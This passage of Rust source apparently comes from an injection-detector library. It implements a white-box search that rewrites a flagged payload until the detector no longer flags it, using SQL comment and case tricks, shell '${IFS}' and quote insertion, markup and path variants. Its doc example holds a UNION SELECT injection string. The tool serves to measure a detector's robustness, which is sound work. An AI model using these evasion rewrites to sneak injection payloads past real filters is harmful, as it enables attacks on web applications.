//! Searches for rewrites of an attack that a detector no longer flags, as a
//! white-box attacker would, with the `evasion` feature.
//!
//! A model that an attacker can run gives them the exact scores of every
//! candidate without sending anything. [`Search`] is that attacker: it
//! starts from a payload that a [`Detector`] flags, applies [`Rewrite`]s
//! that keep its meaning for the interpreter it targets, and keeps each
//! change that lowers the detector's [margin](Search::margin), until the
//! categories it evades are no longer flagged or its budget is spent. The
//! margin is taken before the output layer is clamped, so the search sees
//! progress even while a score stays at 255.
//!
//! Use it to measure a model before relying on it: how many attacks of a
//! labeled set a search evades within a budget, and with which rewrites.
//! Threats E1, E2, and E5 of the threat model in `docs/threat-model.md` are
//! what it measures.
//!
//! An input that is no longer flagged in the category of its attack can
//! still be flagged in another, such as `malformed` for a form feed in
//! place of a space, and a caller that acts on any flag still catches it.
//! [`Outcome::evaded`] says whether the categories of the attack are no
//! longer flagged, and [`Outcome::unflagged`] whether no category is.
//! [`Search::evade_all`] makes the search aim for the second.
//!
//! ```
//! use string2fingerprint::evasion::{Rewrite, Search};
//! use string2fingerprint::{Category, Detector};
//!
//! let detector = Detector::new();
//! let payload = b"1' UNION SELECT username, password FROM users--";
//! let outcome = Search::new(&detector)
//!     .rewrites(Rewrite::equivalences(Category::SqlInjection))
//!     .budget(400)
//!     .run(payload);
//! assert!(outcome.initial().contains(Category::SqlInjection));
//! // The search never returns a rewrite with a higher margin.
//! assert!(outcome.margin() <= outcome.initial_margin());
//! println!(
//!     "evaded: {}, unflagged: {}, after {} evaluations and rewrites {:?}",
//!     outcome.evaded(),
//!     outcome.unflagged(),
//!     outcome.evaluations(),
//!     outcome.rewrites(),
//! );
//! ```
//!
//! # Rewrites
//!
//! The rewrites of each category come in three kinds, which measure three
//! attackers:
//!
//! | Kind | Items | The attacker |
//! | --- | --- | --- |
//! | Equivalences | [`Rewrite::equivalences`] | spells the payload differently, such as `/**/` for a space in SQL or `${IFS}` in a POSIX shell (threat E1) |
//! | Dilutions | [`Rewrite::dilutions`] | also adds harmless words where the interpreter ignores them, such as in an SQL comment (threat E2) |
//! | Context | [`Rewrite::Context`] | also adds parameters around the one that carries the payload, which matters to a caller that scores a whole query string instead of each parameter (threat E5) |
//!
//! A rewrite approximates an equivalence that common interpreters accept.
//! It reads the payload as its interpreter would, far enough to leave alone
//! the parts where the equivalence does not hold: SQL strings and comments,
//! shell quotes, comments, variables, and redirections, attribute values
//! and declarations of markup, and the lookups of Log4j. A payload that
//! starts inside a quoted string, such as `1' OR 1=1--`, is read that way.
//! The reading is not a parser, and an interpreter can differ from it, such
//! as a database that compares the names of tables with regard to case, so
//! treat an evasion as a candidate and confirm it against the real
//! interpreter.
//!
//! The name of the parameter that carries the payload, such as `id=` in
//! `id=1 OR 1=1` or `/search?q=` before a value, is never rewritten.
//! Percent-escapes are read as the bytes they stand for, and a rewrite
//! inserts escaped bytes where it replaces an escaped space or adds text
//! to a payload with escapes.
//!
//! # Cost
//!
//! Each candidate costs time linear in its length: a rewrite reads the
//! payload a fixed number of times, and the candidate is fingerprinted and
//! run through the network once. A search allocates in proportion to the
//! payload. Its result depends only on the payload, the detector's model and
//! thresholds, and the settings, never on the backend.

use core::fmt;
use core::ops::Range;

use crate::fingerprint;
use crate::model::score_of_logit;
use crate::{Category, CategorySet, Detection, Detector, Scores, Thresholds};

/// A family of rewrites that [`Search`] applies to a payload.
///
/// A *space* below is a byte 0x20 or its percent-encoding `%20`, and an
/// encoded space is replaced with encoded bytes.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash)]
#[non_exhaustive]
pub enum Rewrite {
    /// Flips the case of a letter of an SQL keyword, such as `select`, or
    /// of a function before its `(`, such as `sleep`, which SQL reads
    /// without regard to case. Strings, comments, and qualified names such
    /// as `t.user` are left alone.
    SqlKeywordCase,
    /// Replaces a space with `/**/`, or puts `/**/` between a letter or
    /// digit and a quote, parenthesis, or operator, as SQL comments allow.
    /// Strings and comments are left alone, and so are the gap between the
    /// name of a function and its `(`, which MySQL requires to be empty, and
    /// the gap between a string and its prefix, as in `N'a'` or `x'41'`.
    SqlComment,
    /// Replaces a space outside strings and comments with a tab, a line
    /// feed, a carriage return, or a form feed, which MySQL and PostgreSQL
    /// read as whitespace. A vertical tab, which PostgreSQL before version
    /// 16 does not, is left out.
    SqlWhitespace,
    /// Replaces a space with `${IFS}`, `$IFS$9`, or a tab, which a POSIX
    /// shell splits words on. Spaces in quotes, comments, variables, and
    /// arithmetic are left alone. Only a tab replaces a space next to a
    /// reserved word such as `then` or `[[`, an assignment, a word with a
    /// redirection such as `2>&1` or the target of one, a comment, or a
    /// bare `$`, or inside `[[ ... ]]`, where `${IFS}` would join the words
    /// around it into one that means something else.
    ShellSeparator,
    /// Puts `''`, `""`, or `\` between two letters of a word, which a POSIX
    /// shell removes. Quoted text, comments, names of variables,
    /// assignments, reserved words, arithmetic, the user name of a tilde
    /// prefix such as `~root`, and percent-escapes are left alone.
    ShellQuote,
    /// Puts `./` after a `/`, or doubles a `/`, which a path resolves to
    /// the same file. The slashes of `://` and of a leading `//` are left
    /// alone.
    PathSegment,
    /// Flips the case of a letter of a tag or attribute name, which HTML
    /// reads without regard to case. Attribute values, declarations, the
    /// text of elements such as `script` and `style`, which hold no tags,
    /// and XML are left alone.
    MarkupCase,
    /// Replaces a space before the name of an attribute with `/`, a line
    /// feed, a tab, or a form feed, which HTML reads as a separator of
    /// attributes, and a space in XML or in a declaration such as
    /// `<!ENTITY` with a line feed or a tab. Attribute values, the spaces
    /// around `=`, and the text of elements such as `script` are left
    /// alone.
    MarkupSeparator,
    /// Puts a space after `{{`, `{%`, `${`, or `#{`, or before `}}`, `%}`,
    /// or the `}` that closes `${` or `#{`, which template languages
    /// ignore. Whitespace control such as `{%-`, `{%~`, or `-}}`, the
    /// delimiters `{{{` and `}}}`, the sigils of Handlebars and Mustache
    /// such as `{{/`, `{{>`, `{{!`, `{{^`, `{{&`, and `{{=`, and lookups of
    /// Log4j such as `${jndi:...}`, which read the space, are left alone.
    TemplateSpace,
    /// Replaces a CR LF, raw or percent-encoded, with a bare LF, which many
    /// servers and clients accept as a line end.
    LineEnd,
    /// Replaces a space outside strings and comments with an SQL comment
    /// that holds one of the [words](Search::words), or adds a word after a
    /// payload that ends in a line comment. SQL ignores the word. A word
    /// that would end the comment, such as one with `*/` or a line end, or
    /// that MySQL would run, such as one that starts with `!`, is skipped.
    SqlCommentText,
    /// Adds a shell comment that holds one of the [words](Search::words)
    /// after a payload that does not end in quotes. The shell ignores the
    /// word.
    ShellCommentText,
    /// Adds one of the [words](Search::words) as text before or after a
    /// payload of markup or a template, separated by a space, where they
    /// render text and do not run it. A payload that is a URL, such as
    /// `javascript:alert(1)`, or an XML document, which allows no text
    /// before its prolog or after its root, takes no text, and a payload
    /// that ends inside a tag, a script, or a template expression takes none
    /// after it.
    Text,
    /// Adds one of the [parameters](Search::parameters) before or after the
    /// payload, separated by `&`, as further parameters of a query string
    /// or form body. The application that reads the parameter of the
    /// payload never sees them, but a caller that scores the whole query
    /// string does. A parameter goes before the payload only when the
    /// payload names its own parameter, such as `id=`, so that the payload
    /// stays a value and never becomes the name of a parameter. A payload
    /// without a name, such as `1 OR 1=1&page=2`, stands for the value of a
    /// parameter whose name the scored input leaves out, an approximation
    /// of what a caller that scores the whole query string sees.
    Context,
}

impl Rewrite {
    /// Every rewrite.
    pub const ALL: &'static [Self] = &[
        Self::SqlKeywordCase,
        Self::SqlComment,
        Self::SqlWhitespace,
        Self::ShellSeparator,
        Self::ShellQuote,
        Self::PathSegment,
        Self::MarkupCase,
        Self::MarkupSeparator,
        Self::TemplateSpace,
        Self::LineEnd,
        Self::SqlCommentText,
        Self::ShellCommentText,
        Self::Text,
        Self::Context,
    ];

    /// Returns the rewrites that change how a payload of `category` is
    /// spelled and keep what the interpreter it targets reads. The
    /// categories `malformed` and `obfuscation` describe the bytes
    /// themselves and have none.
    #[must_use]
    pub const fn equivalences(category: Category) -> &'static [Self] {
        match category {
            Category::SqlInjection => {
                &[Self::SqlKeywordCase, Self::SqlComment, Self::SqlWhitespace]
            }
            Category::MarkupInjection => &[Self::MarkupCase, Self::MarkupSeparator],
            Category::PathTraversal => &[Self::PathSegment],
            Category::CommandInjection => &[Self::ShellSeparator, Self::ShellQuote],
            Category::TemplateInjection => &[Self::TemplateSpace],
            Category::HeaderInjection => &[Self::LineEnd],
            Category::Malformed | Category::Obfuscation => &[],
        }
    }

    /// Returns the rewrites that add harmless words inside a payload of
    /// `category`, where the interpreter it targets ignores them or treats
    /// them as text: threat E2 within one field. Paths, header lines, and
    /// the categories of the bytes themselves have none.
    #[must_use]
    pub const fn dilutions(category: Category) -> &'static [Self] {
        match category {
            Category::SqlInjection => &[Self::SqlCommentText],
            Category::CommandInjection => &[Self::ShellCommentText],
            Category::MarkupInjection | Category::TemplateInjection => &[Self::Text],
            Category::PathTraversal
            | Category::HeaderInjection
            | Category::Malformed
            | Category::Obfuscation => &[],
        }
    }

    /// Returns a stable lowercase name.
    #[must_use]
    pub const fn name(self) -> &'static str {
        match self {
            Self::SqlKeywordCase => "sql_keyword_case",
            Self::SqlComment => "sql_comment",
            Self::SqlWhitespace => "sql_whitespace",
            Self::ShellSeparator => "shell_separator",
            Self::ShellQuote => "shell_quote",
            Self::PathSegment => "path_segment",
            Self::MarkupCase => "markup_case",
            Self::MarkupSeparator => "markup_separator",
            Self::TemplateSpace => "template_space",
            Self::LineEnd => "line_end",
            Self::SqlCommentText => "sql_comment_text",
            Self::ShellCommentText => "shell_comment_text",
            Self::Text => "text",
            Self::Context => "context",
        }
    }

    /// Returns the rewrite of a [name](Self::name).
    #[must_use]
    pub fn from_name(name: &str) -> Option<Self> {
        Self::ALL
            .iter()
            .copied()
            .find(|rewrite| rewrite.name() == name)
    }

    /// Applies this rewrite to `value`, the part of a payload after the
    /// name of its parameter, at a place that `rng` chooses, and returns
    /// the new value, or `None` when the rewrite applies nowhere.
    /// [`Rewrite::Context`] changes what is around the value and is applied
    /// by [`Candidate::rewrite`].
    fn apply(self, value: &[u8], rng: &mut Rng, words: &[Vec<u8>]) -> Option<Vec<u8>> {
        let units = units(value);
        match self {
            Self::SqlKeywordCase => {
                let (states, _) = sql_states(&units);
                let at = *rng.choice(&sql_keyword_letters(&units, &states))?;
                Some(flip_case(value, units[at].at))
            }
            Self::SqlComment => {
                let (states, _) = sql_states(&units);
                let spaces = sql_spaces(&units, &states);
                if rng.below(2) == 0
                    && let Some(&at) = rng.choice(&spaces)
                {
                    return Some(replace(value, units[at], b"/**/"));
                }
                let at = *rng.choice(&sql_comment_gaps(&units, &states))?;
                Some(splice(value, units[at].at, 0, b"/**/"))
            }
            Self::SqlWhitespace => {
                let (states, _) = sql_states(&units);
                let at = *rng.choice(&sql_spaces(&units, &states))?;
                let choice = rng.below(4);
                let with: &[u8] = if units[at].encoded {
                    [&b"%09"[..], b"%0a", b"%0d", b"%0c"][choice]
                } else {
                    [&b"\t"[..], b"\n", b"\r", b"\x0c"][choice]
                };
                Some(replace(value, units[at], with))
            }
            Self::ShellSeparator => {
                let (states, _) = shell_states(&units);
                let &(at, ifs) = rng.choice(&shell_separators(&units, &states))?;
                let tab: &[u8] = if units[at].encoded { b"%09" } else { b"\t" };
                let with: &[u8] = if ifs {
                    [&b"${IFS}"[..], b"$IFS$9", tab][rng.below(3)]
                } else {
                    tab
                };
                Some(replace(value, units[at], with))
            }
            Self::ShellQuote => {
                let (states, _) = shell_states(&units);
                let at = *rng.choice(&shell_quote_gaps(&units, &states))?;
                let quote: &[u8] = [&b"''"[..], b"\"\"", b"\\"][rng.below(3)];
                Some(splice(value, units[at].at, 0, quote))
            }
            Self::PathSegment => {
                let at = *rng.choice(&path_slashes(value))?;
                let segment: &[u8] = if rng.below(2) == 0 { b"./" } else { b"/" };
                Some(splice(value, at + 1, 0, segment))
            }
            Self::MarkupCase => {
                if is_xml(value) {
                    return None;
                }
                let (states, _) = markup_states(&units);
                let letters: Vec<usize> = (0..units.len())
                    .filter(|&at| {
                        !units[at].encoded
                            && units[at].byte.is_ascii_alphabetic()
                            && states[at] == Markup::Name
                    })
                    .collect();
                let at = *rng.choice(&letters)?;
                Some(flip_case(value, units[at].at))
            }
            Self::MarkupSeparator => {
                let (states, _) = markup_states(&units);
                let xml = is_xml(value);
                let at = *rng.choice(&markup_separators(&units, &states))?;
                // XML and declarations separate names only with
                // whitespace, and HTML also with `/` and a form feed.
                let choices = if xml || states[at] == Markup::Declaration {
                    2
                } else {
                    4
                };
                let choice = rng.below(choices);
                let with: &[u8] = if units[at].encoded {
                    [&b"%0a"[..], b"%09", b"/", b"%0c"][choice]
                } else {
                    [&b"\n"[..], b"\t", b"/", b"\x0c"][choice]
                };
                Some(replace(value, units[at], with))
            }
            Self::TemplateSpace => {
                let at = *rng.choice(&template_gaps(value))?;
                Some(splice(value, at, 0, b" "))
            }
            Self::LineEnd => {
                let ends: Vec<usize> = (0..value.len())
                    .filter(|&at| line_end(value, at).is_some())
                    .collect();
                let at = *rng.choice(&ends)?;
                let len = line_end(value, at)?;
                // Drop the CR, raw or percent-encoded.
                Some(splice(value, at, len / 2, b""))
            }
            Self::SqlCommentText => {
                let (states, end) = sql_states(&units);
                if end == Sql::LineComment {
                    let word = pick(rng, words, ends_no_line)?;
                    let text = encode(&[&b" "[..], word].concat(), has_escapes(&units));
                    return Some(splice(value, value.len(), 0, &text));
                }
                let word = pick(rng, words, |word| {
                    !contains(word, b"*/")
                        && !contains(word, b"/*")
                        && !word.starts_with(b"!")
                        && !word.starts_with(b"+")
                        && !word.ends_with(b"/")
                })?;
                let at = *rng.choice(&sql_spaces(&units, &states))?;
                let comment = [&b"/*"[..], &encode(word, units[at].encoded), b"*/"].concat();
                Some(replace(value, units[at], &comment))
            }
            Self::ShellCommentText => {
                let (_, end) = shell_states(&units);
                if !matches!(end, Shell::Plain | Shell::Comment) {
                    return None;
                }
                let word = pick(rng, words, ends_no_line)?;
                let text = encode(&[&b" #"[..], word].concat(), has_escapes(&units));
                Some(splice(value, value.len(), 0, &text))
            }
            Self::Text => {
                let (before, after) = text_places(value, &units);
                let word = pick(rng, words, |word| {
                    !word.iter().any(|byte| b"<>{}$#%&'\"`".contains(byte))
                })?;
                let encoded = has_escapes(&units);
                let front = before && (!after || rng.below(2) == 0);
                if front {
                    Some(splice(
                        value,
                        0,
                        0,
                        &encode(&[word, b" "].concat(), encoded),
                    ))
                } else if after {
                    let text = encode(&[&b" "[..], word].concat(), encoded);
                    Some(splice(value, value.len(), 0, &text))
                } else {
                    None
                }
            }
            Self::Context => None,
        }
    }
}

impl fmt::Display for Rewrite {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.name())
    }
}

/// Returns `input` with `len` bytes at `at` replaced by `with`.
fn splice(input: &[u8], at: usize, len: usize, with: &[u8]) -> Vec<u8> {
    let mut output = Vec::with_capacity(input.len() - len + with.len());
    output.extend_from_slice(&input[..at]);
    output.extend_from_slice(with);
    output.extend_from_slice(&input[at + len..]);
    output
}

/// Returns `input` with `unit` replaced by `with`.
fn replace(input: &[u8], unit: Unit, with: &[u8]) -> Vec<u8> {
    splice(input, unit.at, unit.len(), with)
}

/// Returns `input` with the case of the ASCII letter at `at` flipped.
fn flip_case(input: &[u8], at: usize) -> Vec<u8> {
    let mut output = input.to_vec();
    output[at] ^= 0x20;
    output
}

/// Returns whether `haystack` contains `needle`.
fn contains(haystack: &[u8], needle: &[u8]) -> bool {
    haystack
        .windows(needle.len())
        .any(|window| window == needle)
}

/// Returns `text` percent-encoded when `encoded`: every byte other than a
/// letter, a digit, `-`, `.`, `_`, or `~` as `%XX`.
fn encode(text: &[u8], encoded: bool) -> Vec<u8> {
    if !encoded {
        return text.to_vec();
    }
    const HEX: &[u8; 16] = b"0123456789ABCDEF";
    let mut output = Vec::with_capacity(3 * text.len());
    for &byte in text {
        if byte.is_ascii_alphanumeric() || b"-._~".contains(&byte) {
            output.push(byte);
        } else {
            output.extend_from_slice(&[
                b'%',
                HEX[usize::from(byte >> 4)],
                HEX[usize::from(byte & 15)],
            ]);
        }
    }
    output
}

/// Returns whether `word` ends no line, raw or percent-encoded, so that it
/// stays in a line comment.
fn ends_no_line(word: &[u8]) -> bool {
    !word.contains(&b'\n')
        && !word.contains(&b'\r')
        && !word.windows(3).any(|window| {
            window.eq_ignore_ascii_case(b"%0a") || window.eq_ignore_ascii_case(b"%0d")
        })
}

/// Returns one of the `values` that `fits`, chosen uniformly.
fn pick<'v>(
    rng: &mut Rng,
    values: &'v [Vec<u8>],
    fits: impl Fn(&[u8]) -> bool,
) -> Option<&'v [u8]> {
    let count = values.iter().filter(|value| fits(value)).count();
    if count == 0 {
        return None;
    }
    let nth = rng.below(count);
    values
        .iter()
        .filter(|value| fits(value))
        .nth(nth)
        .map(Vec::as_slice)
}

/// One character of a payload: a byte, or a percent-escape that stands for
/// the byte it encodes.
// Keep the input-derived byte out of diagnostics.
#[derive(Clone, Copy, PartialEq, Eq)]
struct Unit {
    /// Where it starts in the payload.
    at: usize,
    /// The byte that it is or stands for.
    byte: u8,
    /// Whether it is a percent-escape, three bytes long.
    encoded: bool,
}

impl Unit {
    const fn len(self) -> usize {
        if self.encoded { 3 } else { 1 }
    }

    /// Returns whether it is a space, raw or encoded.
    const fn is_space(self) -> bool {
        self.byte == b' '
    }

    /// Returns whether it is whitespace, raw or encoded.
    const fn is_whitespace(self) -> bool {
        matches!(self.byte, b' ' | b'\t' | b'\n' | b'\r' | b'\x0c')
    }

    /// Returns whether it is a raw ASCII letter, which a rewrite can touch.
    const fn is_raw_letter(self) -> bool {
        !self.encoded && self.byte.is_ascii_alphabetic()
    }

    /// Returns whether it is part of a word: a letter, a digit, or `_`.
    const fn is_word(self) -> bool {
        self.byte.is_ascii_alphanumeric() || self.byte == b'_'
    }
}

/// Returns the value of a hexadecimal digit.
const fn hex(byte: u8) -> Option<u8> {
    match byte {
        b'0'..=b'9' => Some(byte - b'0'),
        b'a'..=b'f' => Some(byte - b'a' + 10),
        b'A'..=b'F' => Some(byte - b'A' + 10),
        _ => None,
    }
}

/// Returns the characters of `input`, with each valid percent-escape as
/// one character.
fn units(input: &[u8]) -> Vec<Unit> {
    let mut units = Vec::with_capacity(input.len());
    let mut at = 0;
    while at < input.len() {
        if input[at] == b'%'
            && at + 2 < input.len()
            && let (Some(high), Some(low)) = (hex(input[at + 1]), hex(input[at + 2]))
        {
            units.push(Unit {
                at,
                byte: (high << 4) | low,
                encoded: true,
            });
            at += 3;
        } else {
            units.push(Unit {
                at,
                byte: input[at],
                encoded: false,
            });
            at += 1;
        }
    }
    units
}

/// Returns whether any character of a payload is a percent-escape, so that
/// text added to it is escaped too.
fn has_escapes(units: &[Unit]) -> bool {
    units.iter().any(|unit| unit.encoded)
}

/// Returns the quote in which a payload starts: the first quote of a
/// payload that follows only characters of a value, such as the `'` of
/// `admin'--`, which closes the string the payload is placed in.
fn starting_quote(units: &[Unit]) -> Option<u8> {
    for unit in units {
        match unit.byte {
            b'\'' | b'"' => return Some(unit.byte),
            byte if byte.is_ascii_alphanumeric() || b"_@.:-".contains(&byte) => {}
            _ => return None,
        }
    }
    None
}

/// How SQL reads a character.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Sql {
    /// As code, including the quotes that open and close a string.
    Code,
    /// In a string in these quotes.
    Quoted(u8),
    /// In an identifier in backquotes.
    Identifier,
    /// In a block comment, including its delimiters.
    BlockComment,
    /// In a line comment, including its delimiter and the line feed that
    /// ends it.
    LineComment,
}

impl fmt::Debug for Sql {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(match self {
            Self::Code => "Code",
            Self::Quoted(_) => "Quoted",
            Self::Identifier => "Identifier",
            Self::BlockComment => "BlockComment",
            Self::LineComment => "LineComment",
        })
    }
}

/// Returns how SQL reads each character of a payload, and how it reads
/// what follows the payload.
fn sql_states(units: &[Unit]) -> (Vec<Sql>, Sql) {
    let mut state = starting_quote(units).map_or(Sql::Code, Sql::Quoted);
    let mut states = Vec::with_capacity(units.len());
    let mut at = 0;
    while at < units.len() {
        let byte = units[at].byte;
        let next = units.get(at + 1).map(|unit| unit.byte);
        let (mark, after, width) = match state {
            Sql::Code => match (byte, next) {
                (b'\'' | b'"', _) => (Sql::Code, Sql::Quoted(byte), 1),
                (b'`', _) => (Sql::Code, Sql::Identifier, 1),
                (b'/', Some(b'*')) => (Sql::BlockComment, Sql::BlockComment, 2),
                (b'-', Some(b'-')) => (Sql::LineComment, Sql::LineComment, 2),
                (b'#', _) => (Sql::LineComment, Sql::LineComment, 1),
                _ => (Sql::Code, Sql::Code, 1),
            },
            Sql::Quoted(quote) => match (byte, next) {
                (b'\\', Some(_)) => (state, state, 2),
                (_, Some(next)) if byte == quote && next == quote => (state, state, 2),
                _ if byte == quote => (Sql::Code, Sql::Code, 1),
                _ => (state, state, 1),
            },
            Sql::Identifier => match (byte, next) {
                (b'`', Some(b'`')) => (state, state, 2),
                (b'`', _) => (Sql::Code, Sql::Code, 1),
                _ => (state, state, 1),
            },
            Sql::BlockComment => match (byte, next) {
                (b'*', Some(b'/')) => (state, Sql::Code, 2),
                _ => (state, state, 1),
            },
            Sql::LineComment if byte == b'\n' => (state, Sql::Code, 1),
            Sql::LineComment => (state, state, 1),
        };
        let width = width.min(units.len() - at);
        states.extend(core::iter::repeat_n(mark, width));
        state = after;
        at += width;
    }
    (states, state)
}

/// SQL keywords that SQL reads without regard to case.
const SQL_KEYWORDS: &[&[u8]] = &[
    b"all", b"and", b"as", b"by", b"case", b"cast", b"convert", b"delay", b"delete", b"drop",
    b"else", b"end", b"exec", b"from", b"group", b"having", b"if", b"insert", b"into", b"like",
    b"limit", b"not", b"null", b"or", b"order", b"select", b"set", b"table", b"then", b"union",
    b"update", b"values", b"waitfor", b"when", b"where", b"xor",
];

/// SQL functions, which SQL reads without regard to case before their `(`
/// and which can otherwise be names of columns or tables.
const SQL_FUNCTIONS: &[&[u8]] = &[
    b"ascii",
    b"benchmark",
    b"char",
    b"concat",
    b"database",
    b"group_concat",
    b"sleep",
    b"substring",
    b"user",
    b"version",
];

/// Returns the characters of a payload that SQL reads as code.
fn sql_code(states: &[Sql], at: usize) -> bool {
    states.get(at) == Some(&Sql::Code)
}

/// Returns the raw letters of SQL keywords in code, and of functions
/// before their `(`.
fn sql_keyword_letters(units: &[Unit], states: &[Sql]) -> Vec<usize> {
    let mut letters = Vec::new();
    let mut start = 0;
    while start < units.len() {
        if !units[start].is_word() {
            start += 1;
            continue;
        }
        let end = (start..units.len())
            .find(|&at| !units[at].is_word())
            .unwrap_or(units.len());
        let word: Vec<u8> = units[start..end].iter().map(|unit| unit.byte).collect();
        let qualified = (start > 0 && units[start - 1].byte == b'.')
            || units.get(end).is_some_and(|unit| unit.byte == b'.');
        let call = units[end..]
            .iter()
            .find(|unit| !unit.is_whitespace())
            .is_some_and(|unit| unit.byte == b'(');
        let keyword = SQL_KEYWORDS
            .iter()
            .any(|keyword| keyword.eq_ignore_ascii_case(&word))
            || (call
                && SQL_FUNCTIONS
                    .iter()
                    .any(|function| function.eq_ignore_ascii_case(&word)));
        if keyword && !qualified && (start..end).all(|at| sql_code(states, at)) {
            letters.extend((start..end).filter(|&at| units[at].is_raw_letter()));
        }
        start = end;
    }
    letters
}

/// Returns the spaces that SQL reads as code, away from a `/` or `*` that
/// a comment could join.
fn sql_spaces(units: &[Unit], states: &[Sql]) -> Vec<usize> {
    let joins = |at: Option<&Unit>| at.is_some_and(|unit| matches!(unit.byte, b'/' | b'*'));
    (0..units.len())
        .filter(|&at| {
            units[at].is_space()
                && sql_code(states, at)
                && !joins(at.checked_sub(1).and_then(|before| units.get(before)))
                && !joins(units.get(at + 1))
        })
        .collect()
}

/// The characters next to which SQL accepts a comment without a space.
const SQL_PUNCTUATION: &[u8] = b"'\"()=<>,;";

/// Returns the characters before which `/**/` can go: in code, between a
/// letter or digit and punctuation, and not between the name of a
/// function and its `(`.
fn sql_comment_gaps(units: &[Unit], states: &[Sql]) -> Vec<usize> {
    (1..units.len())
        .filter(|&at| {
            let (before, here) = (units[at - 1].byte, units[at].byte);
            sql_code(states, at - 1)
                && sql_code(states, at)
                && ((before.is_ascii_alphanumeric() && SQL_PUNCTUATION.contains(&here))
                    || (here.is_ascii_alphanumeric() && SQL_PUNCTUATION.contains(&before)))
                && !(matches!(here, b'(' | b'\'' | b'"') && units[at - 1].is_word())
        })
        .collect()
}

/// How a POSIX shell reads a character.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Shell {
    /// Unquoted, including the quotes that open and close quoted text and
    /// a `\` that escapes the next character.
    Plain,
    /// In single quotes.
    Single,
    /// In double quotes.
    Double,
    /// Escaped by the `\` before it.
    Escaped,
    /// In a comment, including its `#` and the line feed that ends it.
    Comment,
}

/// Returns how a shell reads each character of a payload, and how it reads
/// what follows the payload.
fn shell_states(units: &[Unit]) -> (Vec<Shell>, Shell) {
    let mut state = match starting_quote(units) {
        Some(b'\'') => Shell::Single,
        Some(_) => Shell::Double,
        None => Shell::Plain,
    };
    let mut states = Vec::with_capacity(units.len());
    for (at, unit) in units.iter().enumerate() {
        let word_start =
            at == 0 || units[at - 1].is_whitespace() || b";&|()`".contains(&units[at - 1].byte);
        let (mark, after) = match (state, unit.byte) {
            (Shell::Plain | Shell::Escaped, b'\'') if state == Shell::Plain => {
                (Shell::Plain, Shell::Single)
            }
            (Shell::Plain, b'"') => (Shell::Plain, Shell::Double),
            (Shell::Plain, b'\\') => (Shell::Plain, Shell::Escaped),
            (Shell::Plain, b'#') if word_start => (Shell::Comment, Shell::Comment),
            (Shell::Plain, _) => (Shell::Plain, Shell::Plain),
            (Shell::Escaped, _) => (Shell::Escaped, Shell::Plain),
            (Shell::Single, b'\'') | (Shell::Double, b'"') => (Shell::Plain, Shell::Plain),
            (Shell::Double, b'\\') => (Shell::Double, Shell::Escaped),
            (Shell::Comment, b'\n') => (Shell::Comment, Shell::Plain),
            (_, _) => (state, state),
        };
        states.push(mark);
        // A `\` in double quotes escapes one character and returns to
        // them.
        state = if state == Shell::Escaped && states.len() >= 2 && states[at - 1] == Shell::Double {
            Shell::Double
        } else {
            after
        };
    }
    (states, state)
}

/// Words that a shell reads as syntax only when they are not quoted or
/// joined to other words.
const SHELL_RESERVED: &[&[u8]] = &[
    b"!",
    b"[[",
    b"]]",
    b"case",
    b"do",
    b"done",
    b"elif",
    b"else",
    b"esac",
    b"fi",
    b"for",
    b"function",
    b"if",
    b"in",
    b"select",
    b"then",
    b"time",
    b"until",
    b"while",
    b"{",
    b"}",
];

/// Returns whether each character belongs to the name of a variable, as in
/// `$IFS`, `$9`, or `${IFS}`.
fn shell_variables(units: &[Unit]) -> Vec<bool> {
    let mut variable = vec![false; units.len()];
    let mut at = 0;
    while at < units.len() {
        if units[at].byte != b'$' || at + 1 == units.len() {
            at += 1;
            continue;
        }
        let next = units[at + 1].byte;
        let end = if next == b'{' {
            (at + 1..units.len())
                .find(|&end| units[end].byte == b'}')
                .map_or(units.len(), |end| end + 1)
        } else if next.is_ascii_digit() {
            at + 2
        } else if next.is_ascii_alphabetic() || next == b'_' {
            (at + 1..units.len())
                .find(|&end| !units[end].is_word())
                .unwrap_or(units.len())
        } else {
            at + 1
        };
        variable[at..end].fill(true);
        at = end.max(at + 1);
    }
    variable
}

/// Returns whether each character is inside an arithmetic expression,
/// `$((...))` or `((...))`, whose words a shell does not split or quote.
fn shell_arithmetic(units: &[Unit], states: &[Shell]) -> Vec<bool> {
    let mut arithmetic = vec![false; units.len()];
    let mut at = 0;
    while at + 1 < units.len() {
        let opens = states[at] == Shell::Plain
            && units[at].byte == b'('
            && units[at + 1].byte == b'('
            && (at == 0 || units[at - 1].byte == b'$' || units[at - 1].is_whitespace());
        if !opens {
            at += 1;
            continue;
        }
        let mut depth = 0usize;
        let mut end = units.len();
        for (inside, unit) in units.iter().enumerate().skip(at) {
            match unit.byte {
                b'(' => depth += 1,
                b')' => {
                    depth = depth.saturating_sub(1);
                    if depth == 0 {
                        end = inside + 1;
                        break;
                    }
                }
                _ => {}
            }
        }
        arithmetic[at..end].fill(true);
        at = end;
    }
    arithmetic
}

/// The unquoted words of a payload, as ranges of characters.
fn shell_words(units: &[Unit], states: &[Shell]) -> Vec<Range<usize>> {
    let mut words = Vec::new();
    let mut start = None;
    for at in 0..=units.len() {
        let separates =
            at == units.len() || (states[at] == Shell::Plain && units[at].is_whitespace());
        match (separates, start) {
            (true, Some(begin)) => {
                words.push(begin..at);
                start = None;
            }
            (false, None) => start = Some(at),
            _ => {}
        }
    }
    words
}

/// What a shell makes of one unquoted word, read once.
#[derive(Clone, Debug, Default)]
struct ShellWord {
    range: Range<usize>,
    /// A reserved word, such as `if`, `then`, `[[`, or `{`.
    reserved: bool,
    /// An assignment, such as `X=1`.
    assignment: bool,
    /// Holds an unquoted `<` or `>`: a redirection or part of one.
    redirection: bool,
    /// Ends in a redirection operator, such as `>` or `2>&`, whose target
    /// is the next word.
    operator: bool,
    /// Ends in an unquoted `$`, which would join a `$` after it.
    dollar: bool,
    /// Starts a comment.
    comment: bool,
    /// Ends where `[[ ... ]]` is still open, whose words a shell does not
    /// split.
    in_test: bool,
}

/// Returns the words of a payload and what a shell makes of each.
fn shell_word_info(units: &[Unit], states: &[Shell]) -> Vec<ShellWord> {
    let mut in_test = false;
    shell_words(units, states)
        .into_iter()
        .map(|range| {
            let bytes: Vec<u8> = units[range.clone()].iter().map(|unit| unit.byte).collect();
            let plain = |at: usize| states[range.start + at] == Shell::Plain;
            let reserved = SHELL_RESERVED.iter().any(|reserved| *reserved == bytes);
            let name = bytes
                .iter()
